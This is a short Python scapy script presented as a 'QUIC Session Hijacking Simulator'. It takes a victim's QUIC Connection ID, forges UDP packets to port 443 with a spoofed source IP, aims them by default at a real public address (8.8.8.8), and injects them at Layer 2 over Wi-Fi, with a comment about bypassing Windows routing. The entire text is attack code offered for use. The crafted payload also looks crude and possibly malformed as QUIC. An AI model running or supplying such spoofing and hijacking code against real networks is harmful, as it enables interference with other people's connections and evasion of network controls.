from scapy.all import Ether, IP, UDP, sendp, Raw
import binascii

print("--- QUIC Session Hijacking Simulator ---")
target_cid_hex = input("Enter an active Connection ID from your auditor (e.g., c7e3f6ca): ").strip()

try:
    dcid_bytes = binascii.unhexlify(target_cid_hex)
    dcid_len = len(dcid_bytes)
except Exception as e:
    print("Invalid CID.")
    exit()

# Crafted payload
quic_payload = b'\xc0\x00\x00\x00\x01' + bytes([dcid_len]) + dcid_bytes + b'\x00'

spoofed_ip = "13.37.13.37" 
target_ip = "8.8.8.8"      

print(f"\n[*] Forging Layer-2 QUIC packet with spoofed Source IP: {spoofed_ip}")
# We wrap the packet in a blank Ethernet frame to bypass Windows routing
packet = Ether() / IP(src=spoofed_ip, dst=target_ip) / UDP(sport=1337, dport=443) / Raw(load=quic_payload)

print("[*] Firing payload...")
# sendp injects at Layer 2 directly into the adapter
sendp(packet, iface="Wi-Fi", count=3, verbose=True)

print("\n[+] Attack complete! Check your auditor terminal.")